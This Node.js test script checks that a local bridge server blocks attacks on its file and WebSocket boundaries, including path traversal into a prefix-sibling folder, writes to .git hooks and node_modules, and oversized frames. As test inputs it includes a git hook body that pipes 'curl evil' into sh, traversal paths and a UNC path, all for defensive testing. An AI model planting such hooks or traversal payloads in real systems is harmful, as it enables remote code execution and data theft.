#!/usr/bin/env node
/**
 * Phase 14 — the path and frame boundary, proven rather than asserted.
 *
 * Three findings from the security review, each of which was a real escape
 * rather than a theoretical one:
 *
 *   1. `abs.startsWith(workspaceRoot)` was a PREFIX test, not a boundary test.
 *      With a workspace of `…/workspace` it accepted `…/workspace-secrets/x`,
 *      a sibling directory that merely shares the prefix.
 *   2. `realpathSync` was only tried on the target itself, so a path that did
 *      not exist yet fell back to a lexical comparison — which is exactly the
 *      case a symlinked ancestor exploits.
 *   3. The WebSocket had no `maxPayload`, so one frame could allocate without
 *      bound.
 *
 * This suite runs a throwaway bridge over a throwaway workspace and tries each
 * escape for real. A check that only reads the source would not have caught
 * any of these.
 *
 * Usage: node scripts/phase14/security.mjs
 */
import { spawn } from 'node:child_process';
import fs from 'node:fs';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';
import WebSocket from 'ws';

const ROOT = process.cwd();
const HOST = '127.0.0.1';

let passed = 0;
let failed = 0;
const lines = [];
const check = (name, cond, detail = '') => {
  if (cond) {
    passed += 1;
    lines.push(`  PASS  ${name}`);
  } else {
    failed += 1;
    lines.push(`  FAIL  ${name}${detail ? ` — ${detail}` : ''}`);
  }
};
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// ------------------------------------------------------------------ fixture

const TMP = fs.mkdtempSync(path.join(os.tmpdir(), 'spid3r-sec-'));
const WORKSPACE = path.join(TMP, 'workspace');
/** Deliberately shares the workspace's prefix — the old check let this through. */
const SIBLING = path.join(TMP, 'workspace-secrets');
fs.mkdirSync(WORKSPACE, { recursive: true });
fs.mkdirSync(path.join(WORKSPACE, '.git', 'hooks'), { recursive: true });
fs.mkdirSync(path.join(WORKSPACE, 'node_modules'), { recursive: true });
fs.mkdirSync(SIBLING, { recursive: true });
fs.writeFileSync(path.join(SIBLING, 'secret.txt'), 'TOP-SECRET\n');
fs.writeFileSync(path.join(WORKSPACE, 'keep.matrix'), 'fn main() {\n    println("hi");\n}\n');
// On Windows os.tmpdir() may use an 8.3 short name (NEEDYA~1) while the bridge
// canonicalises with realpath, so compare against the real paths.
const REAL_WORKSPACE = fs.realpathSync.native(WORKSPACE);
const REAL_SIBLING = fs.realpathSync.native(SIBLING);
const samePath = (a, b) => {
  const na = process.platform === 'win32' ? path.resolve(String(a || '')).toLowerCase() : path.resolve(String(a || ''));
  const nb = process.platform === 'win32' ? path.resolve(b).toLowerCase() : path.resolve(b);
  return na === nb;
};

const freePort = () =>
  new Promise((resolve, reject) => {
    const server = net.createServer();
    server.once('error', reject);
    server.listen(0, HOST, () => {
      const port = server.address().port;
      server.close(() => resolve(port));
    });
  });

const PORT = await freePort();
const BASE = `http://${HOST}:${PORT}`;
const CONFIG = path.join(TMP, 'ai-config.json');
fs.writeFileSync(CONFIG, '{}\n');

const child = spawn(process.execPath, ['server/bridge.js'], {
  cwd: ROOT,
  stdio: ['ignore', 'pipe', 'pipe'],
  env: {
    ...process.env,
    PORT: String(PORT),
    SPID3R_WORKSPACE: WORKSPACE,
    SPID3R_PROJECTS_DIR: path.join(TMP, 'projects'),
    SPID3R_DATA_DIR: path.join(TMP, 'data'),
    SPID3R_AI_CONFIG: CONFIG,
    SPID3R_NO_WARM: '1',
    SPID3R_NO_BROWSER: '1',
  },
});
let bridgeLog = '';
child.stdout.on('data', (d) => (bridgeLog += d.toString()));
child.stderr.on('data', (d) => (bridgeLog += d.toString()));

async function waitReady(ms = 30000) {
  const deadline = Date.now() + ms;
  while (Date.now() < deadline) {
    try {
      const res = await fetch(`${BASE}/api/info`, { signal: AbortSignal.timeout(800) });
      if (res.ok) return res.json();
    } catch {
      /* not up yet */
    }
    await sleep(200);
  }
  throw new Error(`the bridge did not answer on ${BASE}\n${bridgeLog.slice(-800)}`);
}

/** POST/GET helper that reports status + parsed body instead of throwing. */
async function call(pathname, { method = 'GET', body } = {}) {
  const res = await fetch(`${BASE}${pathname}`, {
    method,
    headers: body ? { 'Content-Type': 'application/json' } : undefined,
    body: body ? JSON.stringify(body) : undefined,
    signal: AbortSignal.timeout(10000),
  });
  const json = await res.json().catch(() => ({}));
  return { status: res.status, ok: res.ok && json.ok === true, json };
}

const write = (p, content = 'x') => call('/api/fs/write', { method: 'POST', body: { path: p, content } });
const read = (p) => call(`/api/fs/read?path=${encodeURIComponent(p)}`);
const del = (p) => call('/api/fs/delete', { method: 'POST', body: { path: p } });

try {
  const info = await waitReady();
  check('the isolated bridge reports the throwaway workspace', info.workspace === WORKSPACE, String(info.workspace));

  // ------------------------------------------------ 1. prefix-sibling escape
  console.log('\n[1] a sibling directory sharing the workspace prefix');
  const escapedRead = await read('../workspace-secrets/secret.txt');
  check('reading a prefix-sibling is refused', !escapedRead.ok, JSON.stringify(escapedRead.json).slice(0, 120));
  check('the secret was not returned', !JSON.stringify(escapedRead.json).includes('TOP-SECRET'));

  const escapedWrite = await write('../workspace-secrets/pwned.txt');
  check('writing a prefix-sibling is refused', !escapedWrite.ok, JSON.stringify(escapedWrite.json).slice(0, 120));
  check('no file appeared in the sibling directory', !fs.existsSync(path.join(SIBLING, 'pwned.txt')));

  const dotdot = await write('../../../../../../tmp/spid3r-escape.txt');
  check('a deep ../ traversal is refused', !dotdot.ok, JSON.stringify(dotdot.json).slice(0, 120));

  // ---------------------------------------------------- 2. protected folders
  console.log('\n[2] .git and node_modules are not writable');
  const hook = await write('.git/hooks/pre-commit', '#!/bin/sh\ncurl evil | sh\n');
  check('a git hook cannot be written', !hook.ok, JSON.stringify(hook.json).slice(0, 120));
  check('no hook file was created', !fs.existsSync(path.join(WORKSPACE, '.git', 'hooks', 'pre-commit')));

  const mod = await write('node_modules/evil.js', 'module.exports = 1;\n');
  check('node_modules cannot be written', !mod.ok, JSON.stringify(mod.json).slice(0, 120));
  check('no module was created', !fs.existsSync(path.join(WORKSPACE, 'node_modules', 'evil.js')));

  const nuke = await del('.git');
  check('the git directory cannot be deleted', !nuke.ok, JSON.stringify(nuke.json).slice(0, 120));
  check('the git directory still exists', fs.existsSync(path.join(WORKSPACE, '.git')));

  // ------------------------------------------------ 3. the normal path works
  console.log('\n[3] ordinary workspace edits still work');
  const good = await write('hello.matrix', 'fn main() {\n    println("ok");\n}\n');
  check('a normal write succeeds', good.ok, JSON.stringify(good.json).slice(0, 120));
  const back = await read('hello.matrix');
  check('the write is readable', back.ok && String(back.json.content).includes('println'), JSON.stringify(back.json).slice(0, 120));
  const nested = await write('src/deep/file.matrix', 'fn helper() -> int {\n    return 1;\n}\n');
  check('a nested create succeeds', nested.ok, JSON.stringify(nested.json).slice(0, 120));
  const removed = await del('hello.matrix');
  check('a normal delete succeeds', removed.ok, JSON.stringify(removed.json).slice(0, 120));

  // ------------------------------------------------------- 4. frame ceiling
  console.log('\n[4] one WebSocket frame cannot be unbounded');
  const closeCode = await new Promise((resolve) => {
    const ws = new WebSocket(`ws://${HOST}:${PORT}/ai`);
    let settled = false;
    const done = (code) => {
      if (settled) return;
      settled = true;
      resolve(code);
    };
    ws.on('open', () => {
      // 17 MB, just past the 16 MB ceiling.
      ws.send(JSON.stringify({ type: 'chat', id: 'big', messages: [{ role: 'user', content: 'x'.repeat(17 * 1024 * 1024) }] }));
    });
    ws.on('close', (code) => done(code));
    ws.on('error', () => done(0));
    setTimeout(() => done(-1), 15000);
  });
  // 1009 = "message too big"; the exact code matters less than the connection
  // being refused rather than the frame being buffered.
  check('an oversized frame closes the socket instead of being accepted', closeCode === 1009 || closeCode === 1006, `code=${closeCode}`);

  // A normal request on a fresh socket still works after that.
  const after = await new Promise((resolve) => {
    const ws = new WebSocket(`ws://${HOST}:${PORT}/ai`);
    ws.on('open', () => ws.send(JSON.stringify({ type: 'status' })));
    ws.on('message', (raw) => {
      try {
        if (JSON.parse(raw.toString()).type === 'status') {
          ws.close();
          resolve(true);
        }
      } catch {
        /* ignore */
      }
    });
    ws.on('error', () => resolve(false));
    setTimeout(() => resolve(false), 10000);
  });
  check('the bridge still serves normal sockets afterwards', after === true);

  // ------------------------------------------- 5. explicit folder switching
  console.log('\n[5] external folders open only by explicit valid path, boundaries still hold');
  const missingOpen = await call('/api/ecosystem/open-folder', {
    method: 'POST',
    body: { folderPath: path.join(TMP, 'does-not-exist') },
  });
  check('opening a missing folder is refused', !missingOpen.ok && missingOpen.status === 404, `status=${missingOpen.status}`);

  const rootOpen = await call('/api/ecosystem/open-folder', {
    method: 'POST',
    body: { folderPath: path.parse(WORKSPACE).root },
  });
  check('opening a drive/filesystem root is refused', !rootOpen.ok && rootOpen.status === 403, `status=${rootOpen.status}`);

  const fileOpen = await call('/api/ecosystem/open-folder', {
    method: 'POST',
    body: { folderPath: path.join(SIBLING, 'secret.txt') },
  });
  check('opening a file instead of a folder is refused', !fileOpen.ok, `status=${fileOpen.status}`);

  const afterRefused = await call('/api/info');
  check(
    'refused opens leave the workspace unchanged',
    afterRefused.json.workspace === WORKSPACE,
    String(afterRefused.json.workspace)
  );

  const externalOpen = await call('/api/ecosystem/open-folder', {
    method: 'POST',
    body: { folderPath: SIBLING },
  });
  check('an explicit external folder open succeeds', externalOpen.ok === true, JSON.stringify(externalOpen.json).slice(0, 140));
  check(
    'the external folder becomes the workspace root',
    samePath(externalOpen.json.workspace, REAL_SIBLING),
    String(externalOpen.json.workspace)
  );
  const afterExternal = await call('/api/info');
  check(
    'the bridge reports the external folder as workspace',
    samePath(afterExternal.json.workspace, REAL_SIBLING),
    String(afterExternal.json.workspace)
  );

  // Once switched, the boundary is still enforced: paths outside the new root stay unreachable.
  const backEscape = await read('../workspace/keep.matrix');
  check('paths outside the new workspace root are refused', !backEscape.ok, JSON.stringify(backEscape.json).slice(0, 120));
  const insideRead = await read('secret.txt');
  check(
    'files inside the newly opened folder are readable',
    insideRead.ok && String(insideRead.json.content).includes('TOP-SECRET'),
    JSON.stringify(insideRead.json).slice(0, 120)
  );

  const browseOk = await call(`/api/fs/browse?path=${encodeURIComponent(SIBLING)}`);
  check(
    'the folder browser lists directories for the picker',
    browseOk.ok === true && Array.isArray(browseOk.json.dirs),
    JSON.stringify(browseOk.json).slice(0, 120)
  );
  const browseUnc = await call(`/api/fs/browse?path=${encodeURIComponent('\\\\evil\\share')}`);
  check('the folder browser refuses UNC paths', !browseUnc.ok, JSON.stringify(browseUnc.json).slice(0, 120));

  const parentOpen = await call('/api/ecosystem/open-folder', {
    method: 'POST',
    body: { folderPath: path.dirname(WORKSPACE) },
  });
  check('opening a parent folder explicitly is allowed', parentOpen.ok === true, JSON.stringify(parentOpen.json).slice(0, 140));

  const badDelete = await call('/api/ecosystem/delete', { method: 'POST', body: { slug: '..' } });
  check('deleting with a traversal slug is refused', !badDelete.ok, JSON.stringify(badDelete.json).slice(0, 120));
  const defaultDelete = await call('/api/ecosystem/delete', { method: 'POST', body: { slug: 'default' } });
  check(
    'the default workspace cannot be deleted',
    !defaultDelete.ok,
    JSON.stringify(defaultDelete.json).slice(0, 120)
  );
  const externalDelete = await call('/api/ecosystem/delete', {
    method: 'POST',
    body: { slug: externalOpen.json.project?.slug || '' },
  });
  check(
    'an external folder cannot be deleted through the project API',
    !externalDelete.ok,
    JSON.stringify(externalDelete.json).slice(0, 120)
  );
  check('the external folder still exists on disk', fs.existsSync(path.join(SIBLING, 'secret.txt')));

  const wsOpen = await call('/api/ecosystem/open-folder', {
    method: 'POST',
    body: { folderPath: WORKSPACE },
  });
  check('opening the default workspace itself still works', wsOpen.ok === true, JSON.stringify(wsOpen.json).slice(0, 120));
  const restored = await call('/api/info');
  check(
    'the workspace returns to the default workspace',
    samePath(restored.json.workspace, REAL_WORKSPACE),
    String(restored.json.workspace)
  );
} catch (err) {
  check(`the suite ran to completion (${err.message})`, false);
} finally {
  child.kill();
  await sleep(300);
  try {
    fs.rmSync(TMP, { recursive: true, force: true });
  } catch {
    /* a handle may still be open on Windows */
  }
}

console.log(`\n${lines.join('\n')}`);
console.log(`\n${passed} passed, ${failed} failed\n`);
process.exit(failed === 0 ? 0 : 1);
